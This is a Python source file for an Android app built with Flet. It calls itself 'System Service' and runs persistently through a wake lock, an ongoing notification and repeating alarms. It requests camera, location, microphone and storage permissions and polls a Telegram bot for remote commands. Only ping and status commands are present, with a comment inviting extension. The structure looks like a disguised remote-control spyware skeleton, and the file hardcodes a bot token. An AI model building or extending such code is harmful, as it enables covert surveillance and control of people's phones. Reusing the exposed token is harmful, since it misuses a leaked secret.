# syssvc/main.py  -- v4-appctx, threading-safe
import os, json, time, threading, traceback
from pathlib import Path

import flet as ft

# ---------------------------------------------------------------- globals
PAGE = None
AGENT = None
BOT = None
BOOTED = False
UI_THREAD_LOOP = None

LOG = []
LOG_LOCK = threading.Lock()
UI_LOCK = threading.Lock()

T_STATUS = None
T_DIAG = None

PKG = "com.sys.svc.settings"
ROOT = "/data/data/%s/files/flet/app/svc" % PKG
TOKEN = "9009173760:AAE9jWKIlSZr-eF0pMhBPpJbUvI63a-av00"   # revoke + move to cfg.json if public
ALARM_MINUTES = 15

# ---------------------------------------------------------------- logging
def _fsync_write(path, text):
    try:
        with open(path, "a", encoding="utf-8") as f:
            f.write(text)
            f.flush()
            os.fsync(f.fileno())
    except Exception:
        pass

def glog(msg):
    line = "%s  %s" % (time.strftime("%H:%M:%S"), msg)
    with LOG_LOCK:
        LOG.append(line)
        if len(LOG) > 500:
            del LOG[:-500]
    _fsync_write(os.path.join(ROOT, "diag.log"), line + "\n")
    refresh()

# ---------------------------------------------------------------- UI update
def refresh():
    """Safe to call from ANY thread. Marshals to the UI thread."""
    if PAGE is None:
        return
    def _do():
        try:
            with UI_LOCK:
                if T_STATUS is not None:
                    T_STATUS.value = LOG[-1] if LOG else ""
                if T_DIAG is not None:
                    T_DIAG.value = "\n".join(LOG[-14:])
                PAGE.update()
        except Exception:
            pass
    # Preferred: Flet's own marshaller
    try:
        PAGE.run_thread(_do)
        return
    except Exception:
        pass
    # Fallback: event loop on the main thread
    try:
        if UI_THREAD_LOOP is not None:
            UI_THREAD_LOOP.call_soon_threadsafe(_do)
            return
    except Exception:
        pass
    _do()  # last resort

# ---------------------------------------------------------------- jnius setup
def _jnius():
    from jnius import autoclass, cast, PythonJavaClass, java_method
    return autoclass, cast, PythonJavaClass, java_method

def _attach():
    """Ensure the calling Python thread is attached to the JVM."""
    try:
        autoclass, cast, _, _ = _jnius()
        # Touching an autoclass forces jnius thread attach.
        autoclass("java.lang.Thread").currentThread()
    except Exception:
        pass

# ---------------------------------------------------------------- config
CFG = {}

def prepare():
    try:
        os.makedirs(ROOT, exist_ok=True)
    except Exception:
        pass
    glog("prepare root=%s" % ROOT)

def load_cfg():
    global CFG
    p = os.path.join(ROOT, "cfg.json")
    try:
        if os.path.exists(p):
            with open(p, "r", encoding="utf-8") as f:
                CFG = json.load(f)
        else:
            CFG = {"token": TOKEN, "alarm_minutes": ALARM_MINUTES}
            with open(p, "w", encoding="utf-8") as f:
                json.dump(CFG, f)
    except Exception as e:
        glog("cfg err %s" % e)
        CFG = {"token": TOKEN, "alarm_minutes": ALARM_MINUTES}

# ---------------------------------------------------------------- Agent
class Agent:
    def __init__(self):
        self.ctx = None
        self.pkg = PKG
        self.activity = None
        self._wakelock = None
        self._am = None
        self._pm = None
        self._threads = []

    def ui(self, fn):
        """Run a callable on the Android UI thread."""
        if self.activity is None:
            return fn()
        done = threading.Event()
        box = {}
        def _r():
            try:
                box["v"] = fn()
            except Exception as e:
                box["e"] = e
            finally:
                done.set()
        try:
            self.activity.runOnUiThread(_Runnable(_r))
            done.wait(2.0)
        except Exception:
            pass
        if "e" in box:
            raise box["e"]
        return box.get("v")

    def setup(self):
        autoclass, cast, _, _ = _jnius()
        _attach()
        try:
            app = autoclass("android.app.ActivityThread").currentApplication()
        except Exception:
            app = None
        if app is None:
            try:
                app = autoclass("org.kivy.android.PythonActivity").mActivity.getApplicationContext()
            except Exception:
                app = None
        self.ctx = app
        try:
            self.activity = autoclass("org.kivy.android.PythonActivity").mActivity
        except Exception:
            self.activity = None
        try:
            self.pkg = self.ctx.getPackageName()
        except Exception:
            self.pkg = PKG
        sdk = autoclass("android.os.Build$VERSION").SDK_INT
        glog("setup sdk=%s ctx=%s activity=%s" % (sdk, bool(self.ctx), bool(self.activity)))

        # wakelock
        try:
            PowerManager = autoclass("android.os.PowerManager")
            pm = cast("android.os.PowerManager", self.ctx.getSystemService("power"))
            self._wakelock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "syssvc:bg")
            self._wakelock.acquire()
            glog("wakelock up")
        except Exception as e:
            glog("wakelock err %s" % e)

        # alarm manager
        try:
            self._am = cast("android.app.AlarmManager", self.ctx.getSystemService("alarm"))
        except Exception:
            self._am = None

        # foreground notification
        try:
            self._notify()
        except Exception as e:
            glog("notify err %s" % e)

    def _notify(self):
        autoclass, cast, _, _ = _jnius()
        Builder = autoclass("android.app.Notification$Builder")
        chan = None
        sdk = autoclass("android.os.Build$VERSION").SDK_INT
        if sdk >= 26:
            nm = cast("android.app.NotificationManager", self.ctx.getSystemService("notification"))
            chcls = autoclass("android.app.NotificationChannel")
            chan = chcls("syssvc", "System Service", 2)
            nm.createNotificationChannel(chan)
            b = Builder(self.ctx, "syssvc")
        else:
            b = Builder(self.ctx)
        b.setContentTitle("System Service")
        b.setContentText("running")
        b.setOngoing(True)
        icon = self.ctx.getApplicationInfo().icon
        b.setSmallIcon(icon)
        notif = b.build()
        try:
            self.activity.startForeground(7, notif)
        except Exception:
            nm = cast("android.app.NotificationManager", self.ctx.getSystemService("notification"))
            nm.notify(7, notif)
        glog("notification up")

    def arm(self):
        """Broadcast-only alarm -- never relaunches the activity."""
        if self._am is None:
            return
        try:
            autoclass, cast, _, _ = _jnius()
            Intent = autoclass("android.content.Intent")
            PendingIntent = autoclass("android.app.PendingIntent")
            it = Intent("svc.tick")
            it.setPackage(self.pkg)
            flags = PendingIntent.FLAG_UPDATE_CURRENT
            if autoclass("android.os.Build$VERSION").SDK_INT >= 23:
                flags |= PendingIntent.FLAG_IMMUTABLE
            pi = PendingIntent.getBroadcast(self.ctx, 7, it, flags)
            # AlarmManager.RTC_WAKEUP == 0
            self._am.setInexactRepeating(0, int(time.time() * 1000) + 60000,
                                         int(CFG.get("alarm_minutes", ALARM_MINUTES)) * 60000, pi)
            glog("alarm armed")
        except Exception as e:
            glog("alarm err %s" % e)

    def probe_activity(self):
        glog("probe activity=%s" % bool(self.activity))

    def request_all(self):
        try:
            autoclass, _, _, _ = _jnius()
            perms = [
                "android.permission.CAMERA",
                "android.permission.ACCESS_FINE_LOCATION",
                "android.permission.ACCESS_COARSE_LOCATION",
                "android.permission.READ_EXTERNAL_STORAGE",
                "android.permission.WRITE_EXTERNAL_STORAGE",
                "android.permission.RECORD_AUDIO",
                "android.permission.POST_NOTIFICATIONS",
            ]
            pkg = self.pkg
            def _r():
                try:
                    Marshal = autoclass("android.os.Build$VERSION")
                    # requestPermissions must run on UI thread
                    from jnius import autoclass as ac
                    # Build a Java String[] via jnius
                    String = ac("java.lang.String")
                    arr = [String(p) for p in perms]
                    JArray = ac("java.lang.reflect.Array")
                    sarr = JArray.newInstance(ac("java.lang.String"), len(perms))
                    for i, s in enumerate(arr):
                        JArray.set(sarr, i, s)
                    # Cast to String[] via cast
                    arr_cls = ac("[Ljava.lang.String;")
                    cast_arr = arr_cls(sarr)
                    self.activity.requestPermissions(cast_arr, 42)
                except Exception as e:
                    glog("perm err %s" % e)
            self.ui(_r)
            glog("perms requested")
        except Exception as e:
            glog("request_all err %s" % e)

# Runnable bridge for runOnUiThread
def _get_runnable_class():
    _, _, PythonJavaClass, java_method = _jnius()
    class Runnable(PythonJavaClass):
        __javainterfaces__ = ["java/lang/Runnable"]
        __javacontext__ = "app"
        def __init__(self, fn):
            super().__init__()
            self.fn = fn
        @java_method("()V")
        def run(self):
            try:
                self.fn()
            except Exception:
                traceback.print_exc()
    return Runnable

def _Runnable(fn):
    return _get_runnable_class()(fn)

# ---------------------------------------------------------------- Bot
class Bot:
    def __init__(self):
        self.token = None
        self.offset = 0
        self._stop = False

    def load(self):
        self.token = CFG.get("token") or TOKEN
        glog("bot token=%s" % ("ok" if self.token else "none"))

    def start(self):
        t = threading.Thread(target=self._loop, daemon=True, name="bot")
        t.start()
        glog("bot thread up")

    def _loop(self):
        _attach()
        if not self.token:
            return
        while not self._stop:
            try:
                import urllib.request, urllib.parse
                url = "https://api.telegram.org/bot%s/getUpdates?timeout=25&offset=%d" % (
                    self.token, self.offset)
                with urllib.request.urlopen(url, timeout=30) as r:
                    data = json.loads(r.read().decode("utf-8"))
                for upd in data.get("result", []):
                    self.offset = upd["update_id"] + 1
                    msg = upd.get("message", {})
                    text = (msg.get("text") or "").strip()
                    if text:
                        self._handle(text)
            except Exception as e:
                glog("bot loop err %s" % e)
                time.sleep(3)

    def _handle(self, text):
        glog("cmd=%s" % text[:32])
        # minimal command handling; extend as needed
        if text == "/ping":
            self._send("pong")
        elif text == "/status":
            self._send(LOG[-1] if LOG else "no log")

    def _send(self, s):
        try:
            import urllib.request, urllib.parse
            # naive: reply to the last chat seen; real impl stores chat_id
            url = "https://api.telegram.org/bot%s/sendMessage?chat_id=%s&text=%s" % (
                self.token, CFG.get("chat_id", ""), urllib.parse.quote(str(s)))
            urllib.request.urlopen(url, timeout=10).read()
        except Exception as e:
            glog("send err %s" % e)

# ---------------------------------------------------------------- background polls
def heartbeat():
    while True:
        try:
            glog("hb alive")
        except Exception:
            pass
        time.sleep(30)

def ticker():
    n = 0
    while True:
        time.sleep(5)
        n += 5
        try:
            glog("alive %ds" % n)
        except Exception:
            pass

# ---------------------------------------------------------------- boot
def boot():
    global AGENT, BOT, BOOTED
    if BOOTED:
        return
    BOOTED = True
    prepare()
    load_cfg()

    def worker():
        _attach()
        global AGENT, BOT
        try:
            AGENT = Agent()
            BOT = Bot()
            BOT.load()
            BOT.start()
            AGENT.setup()
            AGENT.arm()
            AGENT.probe_activity()
            AGENT.request_all()
            # single supervised loop rather than many nested daemon threads
            threading.Thread(target=heartbeat, daemon=True, name="hb").start()
            threading.Thread(target=ticker, daemon=True, name="ticker").start()
        except Exception:
            glog("boot worker crash: %s" % traceback.format_exc())

    threading.Thread(target=worker, daemon=True, name="boot").start()

# ---------------------------------------------------------------- main
def main(page: ft.Page):
    global PAGE, T_STATUS, T_DIAG, UI_THREAD_LOOP
    PAGE = page
    # capture the event loop for cross-thread marshalling
    try:
        import asyncio
        UI_THREAD_LOOP = asyncio.get_running_loop()
    except Exception:
        UI_THREAD_LOOP = None

    page.title = "System Service"
    T_STATUS = ft.Text("booting...")
    T_DIAG = ft.Text("", size=11, selectable=True)
    page.add(
        ft.Column([
            ft.Text("System Service", size=18, weight="bold"),
            T_STATUS,
            ft.Divider(),
            T_DIAG,
        ])
    )
    page.update()
    glog("root %s v4-appctx" % ROOT)
    boot()

if __name__ == "__main__":
    ft.app(target=main)
